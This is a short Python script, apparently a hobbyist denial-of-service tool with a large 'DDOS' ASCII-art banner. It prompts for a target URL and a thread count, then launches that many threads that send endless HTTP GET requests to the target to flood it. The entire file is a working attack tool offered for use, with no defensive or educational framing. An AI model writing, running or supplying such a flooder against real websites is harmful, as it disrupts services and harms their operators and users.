import colorama
import threading
import requests
RED = '\033[31m'
def dos(target):
    while True:
        try:
            res = requests.get(target)
            print("Request sent!")
        except requests.exceptions.ConnectionError:
            print("[!!!] " + "Connection error!")
 
threads = 20

print(f"""{RED}

DDDDDDDDDDDDD      DDDDDDDDDDDDD             OOOOOOOOO        SSSSSSSSSSSSSSS 
D::::::::::::DDD   D::::::::::::DDD        OO:::::::::OO    SS:::::::::::::::S
D:::::::::::::::DD D:::::::::::::::DD    OO:::::::::::::OO S:::::SSSSSS::::::S
DDD:::::DDDDD:::::DDDD:::::DDDDD:::::D  O:::::::OOO:::::::OS:::::S     SSSSSSS
  D:::::D    D:::::D D:::::D    D:::::D O::::::O   O::::::OS:::::S            
  D:::::D     D:::::DD:::::D     D:::::DO:::::O     O:::::OS:::::S            
  D:::::D     D:::::DD:::::D     D:::::DO:::::O     O:::::O S::::SSSS         
  D:::::D     D:::::DD:::::D     D:::::DO:::::O     O:::::O  SS::::::SSSSS    
  D:::::D     D:::::DD:::::D     D:::::DO:::::O     O:::::O    SSS::::::::SS  
  D:::::D     D:::::DD:::::D     D:::::DO:::::O     O:::::O       SSSSSS::::S 
  D:::::D     D:::::DD:::::D     D:::::DO:::::O     O:::::O            S:::::S
  D:::::D    D:::::D D:::::D    D:::::D O::::::O   O::::::O            S:::::S
DDD:::::DDDDD:::::DDDD:::::DDDDD:::::D  O:::::::OOO:::::::OSSSSSSS     S:::::S
D:::::::::::::::DD D:::::::::::::::DD    OO:::::::::::::OO S::::::SSSSSS:::::S
D::::::::::::DDD   D::::::::::::DDD        OO:::::::::OO   S:::::::::::::::SS 
DDDDDDDDDDDDD      DDDDDDDDDDDDD             OOOOOOOOO      SSSSSSSSSSSSSSS

""")
blue='\033[36m'
g='\033[32;1m' 
url = input(f"{g}Enter URL>>{blue} ")
y='\033[1;33m'
try:
    threads = int(input(f"{y}Threads: "))
except ValueError:
    exit(f"{RED}Threads count is incorrect!")
 
if threads == 0:
    exit("{RED}Threads count is incorrect!")
 
if not url.__contains__("http"):
    exit("{RED}URL doesnt contains http or https!")
 
if not url.__contains__("."):
    exit("{RED}Invalid domain!")
for i in range(0, threads):
    thr = threading.Thread(target=dos, args=(url,))
    thr.start()
    print(f"{g}", str(i + 1) + " threads started!")
#Console @Bash01001